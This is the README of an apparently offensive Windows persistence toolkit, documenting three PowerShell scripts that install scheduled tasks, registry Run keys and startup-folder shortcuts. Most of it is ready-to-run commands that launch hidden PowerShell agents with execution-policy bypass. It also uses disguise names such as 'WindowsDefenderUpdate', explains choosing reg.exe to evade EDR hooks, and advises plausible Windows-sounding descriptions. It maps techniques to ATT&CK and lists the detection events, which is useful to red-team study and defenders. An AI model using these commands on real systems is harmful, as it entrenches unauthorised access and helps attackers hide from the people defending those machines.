# persist/

Persistence mechanisms using Windows-native scheduling, registry, and COM objects. No custom binaries, no kernel modules — everything survives a reboot using LoLBins and APIs already present on every Windows install.

---

## Scripts

### `schtask_persist.ps1` — Scheduled task persistence

**ATT&CK:** T1053.005 — Scheduled Task/Job: Scheduled Task

Three modes: `add` a task, `list` all tasks, `remove` by name. Wraps `schtasks.exe` (LoLBin) with a clean interface. Supports common triggers and optional SYSTEM execution. Task names default to innocuous-sounding strings.

```powershell
# Persist on user logon (no admin)
.\schtask_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

# Every 30 minutes as SYSTEM (admin required)
.\schtask_persist.ps1 -Mode add -Command "cmd /c C:\agent.bat" -Trigger minute -Interval 30 -System -TaskName SvcMonitor

# On system startup
.\schtask_persist.ps1 -Mode add -Command "C:\Windows\Temp\beacon.exe" -Trigger onstart -System

# Audit all tasks
.\schtask_persist.ps1 -Mode list

# Clean up
.\schtask_persist.ps1 -Mode remove -TaskName SystemHealthMonitor
```

**Output:**
```
[*] Creating scheduled task: SystemHealthMonitor
    Trigger : onlogon
    Command : powershell -w hidden -c C:\Windows\Temp\agent.ps1
    RunAs   : current user
[+] Task created: SystemHealthMonitor
```

**Trigger reference:**

| Trigger | When it fires | Admin needed? |
|---------|--------------|--------------|
| `onlogon` | Any user logs in | No |
| `onstart` | System boots | Yes (SYSTEM) |
| `minute` | Every N minutes | No |
| `hourly` | Every hour | No |
| `daily` | Once per day | No |

**How it works:**

Wraps `schtasks /create` with the appropriate `/sc` (schedule class) and `/mo` (modifier) flags:
```powershell
schtasks /create /tn "SystemHealthMonitor" /sc onlogon /tr "powershell ..." /ru "" /f
```
`/f` forces overwrite if the task already exists. `/ru ""` runs as the currently logged-on user; `/ru "NT AUTHORITY\SYSTEM"` requires admin and runs even when no user is logged on.

**OPSEC:** Events 4698 (task created), 4688 (schtasks.exe), 4699 (task deleted). Microsoft-Windows-TaskScheduler/Operational log records all task lifecycle events. Task name and action are visible to any user via `schtasks /query`.

---

### `registry_persist.ps1` — Registry Run key persistence

**ATT&CK:** T1547.001 — Boot or Logon Autostart Execution: Registry Run Keys

Three modes: `add` a Run key entry, `list` all Run and RunOnce entries across HKCU and HKLM, `remove` by value name. Uses `reg.exe` (LoLBin) rather than PowerShell's registry provider to reduce the EDR footprint of PS-based registry writes.

```powershell
# User-level persistence — no admin required
.\registry_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

# System-level persistence — admin required
.\registry_persist.ps1 -Mode add -Command "C:\agent.exe" -Hive HKLM -KeyName SvcUpdate

# Audit all Run key entries (HKCU + HKLM, Run + RunOnce)
.\registry_persist.ps1 -Mode list

# Remove
.\registry_persist.ps1 -Mode remove -KeyName WindowsDefenderUpdate
```

**Output:**
```
[*] Writing Run key: HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WindowsDefenderUpdate
    Value: powershell -w hidden -c C:\Windows\Temp\agent.ps1
[+] Run key added: WindowsDefenderUpdate
    Fires at next logon for current user
```

**Run key locations:**

| Hive | Key | Scope | Admin? |
|------|-----|-------|--------|
| HKCU | `SOFTWARE\Microsoft\Windows\CurrentVersion\Run` | Current user at logon | No |
| HKLM | `SOFTWARE\Microsoft\Windows\CurrentVersion\Run` | All users at logon | Yes |
| HKCU | `SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce` | Current user, fires once | No |

**How it works:**

```powershell
reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v WindowsDefenderUpdate /t REG_SZ /d "..." /f
```

`reg.exe` is used instead of `Set-ItemProperty` because some EDR solutions have higher-fidelity hooks on PowerShell's `Microsoft.PowerShell.Core\Registry::` provider calls than on `reg.exe` child process spawns.

**OPSEC:** Events 4657 (registry value modified, if object access auditing is enabled), 4688 (reg.exe). Run keys are one of the most-monitored persistence mechanisms — consider startup folder or scheduled tasks in high-security environments.

---

### `startup_persist.ps1` — Startup folder .lnk persistence

**ATT&CK:** T1547.001 — Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder

Three modes: `add` a `.lnk` shortcut to the startup folder, `list` all startup items, `remove` by link name. Uses the `WScript.Shell` COM object to create shortcuts — the same API Windows Explorer uses. Shortcut window style is set to minimized (7) to reduce visual footprint.

```powershell
# Drop shortcut for current user — no admin required
.\startup_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

# All-users startup — admin required
.\startup_persist.ps1 -Mode add -Command "C:\agent.exe" -Scope all -LinkName SvcHelper

# Inspect both startup folders (user + all-users) with resolved targets
.\startup_persist.ps1 -Mode list

# Remove
.\startup_persist.ps1 -Mode remove -LinkName SystemUpdate
```

**Output:**
```
[*] Creating startup shortcut: C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\SystemUpdate.lnk
    Target : powershell
    Args   : -w hidden -c C:\Windows\Temp\agent.ps1
    Scope  : user
[+] Shortcut created: ...\SystemUpdate.lnk
    Fires at next logon for current user
```

**Startup folder locations:**

| Scope | Path | Admin? |
|-------|------|--------|
| Per-user | `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` | No |
| All-users | `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp` | Yes |

**How it works:**

```powershell
$shell    = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut($lnkPath)
$shortcut.TargetPath  = $exe
$shortcut.Arguments   = $args
$shortcut.WindowStyle = 7   # minimized
$shortcut.Save()
```

`WScript.Shell.CreateShortcut()` writes a standard Windows `.lnk` file parsed natively by Explorer at logon. No binary format knowledge required. The `list` mode resolves `.lnk` targets using the same COM object, giving the actual executable and arguments rather than just the file name.

**Comparison with Run keys:**

| Mechanism | Admin | Visibility | EDR attention |
|-----------|-------|-----------|--------------|
| HKCU Run key | No | `reg query` / regedit | High |
| Startup folder | No | Explorer / dir | Medium |
| Scheduled task (onlogon) | No | `schtasks /query` | High |

**OPSEC:** Sysmon event 11 (file created) on `.lnk` drop. Contents visible to any user with filesystem access to the startup folder. `-Description` parameter sets the shortcut description visible in file properties — use a plausible Windows-sounding string.

---

## Persistence comparison

```powershell
# Low-priv, least visible: startup folder shortcut
.\startup_persist.ps1  -Mode add -Command "powershell -w hidden -ep bypass -f C:\Windows\Temp\a.ps1"

# Low-priv, more common: HKCU Run key
.\registry_persist.ps1 -Mode add -Command "powershell -w hidden -ep bypass -f C:\Windows\Temp\a.ps1"

# Low-priv, scheduled: task at logon
.\schtask_persist.ps1  -Mode add -Command "powershell -w hidden -ep bypass -f C:\Windows\Temp\a.ps1"

# Admin, most reliable: SYSTEM task on startup
.\schtask_persist.ps1  -Mode add -Command "C:\Windows\Temp\a.exe" -Trigger onstart -System -TaskName SvcUpdate
```
